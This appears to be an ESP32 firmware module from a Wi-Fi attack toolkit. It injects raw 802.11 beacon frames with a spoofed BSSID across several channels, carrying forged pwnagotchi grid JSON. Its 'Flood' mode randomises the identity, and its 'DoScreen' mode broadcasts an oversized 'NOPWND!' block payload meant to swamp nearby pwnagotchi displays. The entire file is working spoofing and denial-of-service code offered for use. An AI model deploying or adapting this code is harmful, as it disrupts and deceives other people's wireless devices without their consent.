#pragma once
// PwnGrid Spam - FAITHFUL port of V1 send_pwnagotchi_beacon()/beacon_task()/
// displaySpamStatus()/loadFacesAndNames(). Broadcasts fake pwnagotchi
// advertisement beacons: the grid JSON carried in vendor-specific IEs (tag
// 0xDE / 222, chunked at 255 bytes) on channels {1,6,11,12,13}. Screen is
// pixel-identical to V1: "PwnGrid Spam Running..." + Flood/DoScreen toggles +
// Face/Name + Channel. Keys (ctx.key): 'd' toggle DoScreen (PWND flood), 'f'
// toggle Flood (random identity), ENTER/BACK stop. Faces/names from SD
// /evil/config/pwngridspam.txt. Device-agnostic: Display/Nav/key/Storage/radio.
#include <Arduino.h>
#include <cstdio>
#include <cstring>
#include <vector>
#include <esp_wifi.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"     // V1 menuTextUnFocusedColor (user-themable)
#include "../../core/wifi_raw.h"   // raw 802.11 TX enabler (shared)
#include "../../core/layout.h"     // responsive layout helpers (lay::px/body/title)

namespace evil {

class PwnGridSpamModule : public Module {
 public:
  const char* name() const override { return "PwnGrid Spam"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 18; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);   // WiFi stack up (arbiter brings it up as STA)
    // V1 send_pwnagotchi_beacon_main(): STANDALONE esp_wifi_set_mode(WIFI_MODE_AP),
    // NOT associated to any network, raw TX on WIFI_IF_AP (ino L16241,16081). The
    // arbiter's wifiStaUp() may auto-connect to saved creds; undo that and switch
    // to AP so the interface, mode and per-frame channel residency match V1.
    esp_wifi_disconnect();
    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_start();
    faces_.clear();
    names_.clear();
    loadFacesAndNames();            // V1 /evil/config/pwngridspam.txt
    if (faces_.empty()) faces_.push_back("(\xE2\x8C\x90\xE2\x96\xA0_\xE2\x96\xA0)");  // (⌐■_■) fallback
    if (names_.empty()) names_.push_back("pwnV2");
    dosPwnd_ = false;
    changeIdentity_ = false;
    faceIdx_ = nameIdx_ = chanIdx_ = 0;
    txFaceIdx_ = 0; txChanIdx_ = 0;
    sent_ = 0;
    lastTick_ = 0;
    ctx.display.clear(color::Black);   // V1 clears once, then padded overwrite
    draw(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    // V1: ENTER stops (waitAndReturnToMenu); keys d/f toggle modes.
    if (ctx.nav == Nav::SELECT || ctx.nav == Nav::BACK) return Tick::DONE;
    if (ctx.key == 'd') { dosPwnd_ = !dosPwnd_; Serial.printf("DoScreen %s.\n", dosPwnd_ ? "enabled" : "disabled"); }
    if (ctx.key == 'f') { changeIdentity_ = !changeIdentity_; Serial.printf("Change Identity %s.\n", changeIdentity_ ? "enabled" : "disabled"); }

    uint32_t now = millis();
    if (now - lastTick_ < 200) return Tick::CONTINUE;   // V1 200ms cadence
    lastTick_ = now;

    // --- TX: V1 beacon_task() pattern (ino L16097-16118), one send per 200ms.
    // In V1 the FreeRTOS task is DECOUPLED from the display: it transmits each
    // face on ALL 5 channels (face outer, channel inner) before advancing the
    // face, with the name TIED to the face index (names[i % num_names]). dos
    // mode sends pwnd_faces[0]/pwnd_names[0] cycling the 5 channels.
    uint8_t txCh = kChannels[txChanIdx_];
    if (dosPwnd_) {
      sendBeacon(txCh, kPwndFace, kPwndName);
    } else {
      sendBeacon(txCh, faces_[txFaceIdx_ % faces_.size()].c_str(),
                 names_[txFaceIdx_ % names_.size()].c_str());
    }
    if (++txChanIdx_ >= kNumChan) {          // inner channel loop wrapped
      txChanIdx_ = 0;
      if (!dosPwnd_) txFaceIdx_ = (txFaceIdx_ + 1) % faces_.size();  // advance face
    }

    draw(ctx);

    // --- Display: V1 displaySpamStatus() advances its OWN face/name/channel
    // indices each 200ms tick, independent of the TX task (ino L16176-16178).
    faceIdx_ = (faceIdx_ + 1) % faces_.size();
    nameIdx_ = (nameIdx_ + 1) % names_.size();
    chanIdx_ = (chanIdx_ + 1) % kNumChan;
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    Serial.printf("[pwngrid] stop, sent %lu beacons\n", (unsigned long)sent_);
    radio().release();
    // V1 displaySpamStatus ENTER -> waitAndReturnToMenu("Back to menu").
    Display& d = ctx.display; d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); d.text(lay::px(d, 10), d.height() / 2 - lay::px(d, 8), "Back to menu");
    d.flush(); delay(800);
  }

 private:
  static constexpr int kNumChan = 5;

  // V1 beacon_frame_template (36 bytes): FC, dur, broadcast DA, SA/BSSID
  // de:ad:be:ef:de:ad, seq, timestamp, interval 0x64, capability 0x11 0x04.
  static const uint8_t kTemplate[36];
  static const char* kPwndFace;  // V1 pwnd_faces[0]
  static const char* kPwndName;  // V1 pwnd_names[0]
  static const uint8_t kChannels[kNumChan];

  // V1 generate_random_identity(): 64 lowercase hex chars.
  String randomIdentity() {
    static const char hx[] = "0123456789abcdef";
    String s; s.reserve(64);
    for (int i = 0; i < 64; ++i) s += hx[random(0, 16)];
    return s;
  }

  // Minimal JSON string escaper (matches ArduinoJson serializeJson output for
  // the fields used: escapes " \ and control chars; UTF-8 bytes pass through).
  static void jsonEsc(String& out, const char* s) {
    for (const char* p = s; *p; ++p) {
      unsigned char c = (unsigned char)*p;
      switch (c) {
        case '"':  out += "\\\""; break;
        case '\\': out += "\\\\"; break;
        case '\n': out += "\\n"; break;
        case '\r': out += "\\r"; break;
        case '\t': out += "\\t"; break;
        default:
          if (c < 0x20) { char b[8]; snprintf(b, sizeof(b), "\\u%04x", c); out += b; }
          else out += (char)c;
      }
    }
  }

  // V1 send_pwnagotchi_beacon(): build the grid JSON, chunk into 0xDE vendor
  // IEs (255 bytes max per chunk), TX on the channel.
  void sendBeacon(uint8_t channel, const char* face, const char* name) {
    // Serialise JSON in V1's exact key order (ArduinoJson insertion order).
    String j;
    j.reserve(512);
    j += "{\"pal\":true,\"name\":\"";
    jsonEsc(j, name);
    j += "\",\"face\":\"";
    jsonEsc(j, face);
    j += "\",\"epoch\":1,\"grid_version\":\"1.10.3\",\"identity\":\"";
    if (changeIdentity_) j += randomIdentity();
    else                 j += "32e9f315e92d974342c93d0fd952a914bfb4e6838953536ea6f63d54db6b9610";
    j += "\",\"pwnd_run\":0,\"pwnd_tot\":0,\"session_id\":\"a2:00:64:e6:0b:8b\","
         "\"timestamp\":0,\"uptime\":0,\"version\":\"1.8.4\",\"policy\":{"
         "\"advertise\":true,\"bond_encounters_factor\":20000,\"bored_num_epochs\":0,"
         "\"sad_num_epochs\":0,\"excited_num_epochs\":9999}}";

    uint16_t jlen = j.length();
    if (jlen > 2048) jlen = 2048;                      // V1 DynamicJsonDocument(2048) cap
    int fb = (int)sizeof(kTemplate);
    memcpy(frame_, kTemplate, sizeof(kTemplate));
    for (int i = 0; i < jlen; ++i) {
      if (i == 0 || i % 255 == 0) {
        frame_[fb++] = 0xde;                           // vendor IE tag 222
        uint8_t plen = (jlen - i < 255) ? (uint8_t)(jlen - i) : 255;
        frame_[fb++] = plen;
      }
      frame_[fb++] = (uint8_t)j[i];
    }
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    esp_wifi_80211_tx(WIFI_IF_AP, frame_, fb, false);   // V1 TX interface (ino L16081)
    ++sent_;
  }

  // V1 loadFacesAndNames(): /evil/config/pwngridspam.txt lines "faces=a,b,.."
  // and "names=a,b,..", quotes stripped, \n unescaped.
  void loadFacesAndNames() {
    storage().forEachLine("/evil/config/pwngridspam.txt", [&](const String& raw) {
      String line = raw;
      if (line.startsWith("faces=")) parseList(line.substring(6), faces_, true);
      else if (line.startsWith("names=")) parseList(line.substring(6), names_, false);
      return true;
    });
    // Guard: a board whose SD lacks the config leaves these empty, and draw()/TX index them
    // directly (faces_[faceIdx_]) and with % faces_.size() -> out-of-bounds read + divide-by-zero
    // crash. Seed one default each so the module is always safe. No effect when the file exists.
    if (faces_.empty()) faces_.push_back("(o_o)");
    if (names_.empty()) names_.push_back("pwnagotchi");
  }
  void parseList(String v, std::vector<String>& out, bool unescapeNl) {
    v.replace("\"", "");
    v.trim();
    if (unescapeNl) v.replace("\\n", "\n");
    int start = 0, end;
    while ((end = v.indexOf(',', start)) != -1) {
      out.push_back(v.substring(start, end));
      start = end + 1;
    }
    out.push_back(v.substring(start));
  }

  // V1 displaySpamStatus() pixel layout (text size 1.5, one clear then padded
  // overwrite). Trailing spaces erase prior content exactly as V1 did; '\n' in
  // the Face/Name strings wraps to the next line like V1. Text color is V1
  // menuTextUnFocusedColor (ino L16128, user-themable) on TFT_BLACK.
  void draw(Context& ctx) {
    Display& d = ctx.display;
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    d.text(lay::px(d, 5), lay::px(d, 10), "PwnGrid Spam Running...");
    char b[64];
    snprintf(b, sizeof(b), "Flood:%s", changeIdentity_ ? "1" : "0");
    d.text(lay::px(d, 20), lay::px(d, 30), b);
    snprintf(b, sizeof(b), "DoScreen:%s", dosPwnd_ ? "1" : "0");
    d.text(lay::px(d, 100), lay::px(d, 30), b);
    if (!dosPwnd_) {
      String f = "Face: \n" + faces_[faceIdx_] + "                                              ";
      d.text(lay::px(d, 5), lay::px(d, 50), f.c_str());
      String n = "Name:                  \n" + names_[nameIdx_ % names_.size()] + "                                              ";
      d.text(lay::px(d, 5), lay::px(d, 80), n.c_str());
    } else {
      // V1 ino L16168/16170: Face = "NOPWND!" + 17 blocks, Name = 22 blocks.
      d.text(lay::px(d, 5), lay::px(d, 50), "Face:\nNOPWND!\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0");
      d.text(lay::px(d, 5), lay::px(d, 80), "Name:\n\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0");
    }
    snprintf(b, sizeof(b), "Channel: %d  ", kChannels[chanIdx_]);
    d.text(lay::px(d, 5), lay::px(d, 110), b);
    d.flush();
  }

  bool dosPwnd_ = false, changeIdentity_ = false;
  std::vector<String> faces_, names_;
  size_t faceIdx_ = 0, nameIdx_ = 0;   // display indices (V1 displaySpamStatus)
  int chanIdx_ = 0;                    // display channel index
  size_t txFaceIdx_ = 0;              // TX face index (V1 beacon_task, decoupled)
  int txChanIdx_ = 0;                // TX channel index (inner loop)
  uint32_t sent_ = 0, lastTick_ = 0;
  uint8_t frame_[2200];
};

inline const uint8_t PwnGridSpamModule::kChannels[kNumChan] = {1, 6, 11, 12, 13};

inline const uint8_t PwnGridSpamModule::kTemplate[36] = {
    0x80, 0x00, 0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
    0xde, 0xad, 0xbe, 0xef, 0xde, 0xad,
    0xde, 0xad, 0xbe, 0xef, 0xde, 0xad,
    0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x64, 0x00,
    0x11, 0x04};

// V1 pwnd_faces[0] / pwnd_names[0] (ino L16085/16088): the EXACT "NOPWND!" wall
// carried in the grid JSON when DoScreen flood is on. Face = "NOPWND!" + 46
// blocks + embedded '\n' + 46 blocks (92 blocks); Name = 273 blocks. The byte
// content drives the 0xDE IE chunking and the broadcast frame, so it is bit-for-
// bit identical to V1.
inline const char* PwnGridSpamModule::kPwndFace =
    "NOPWND!\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0"
    "\n"
    "\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0";
inline const char* PwnGridSpamModule::kPwndName =
    "\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0\xE2\x96\xA0";

}  // namespace evil
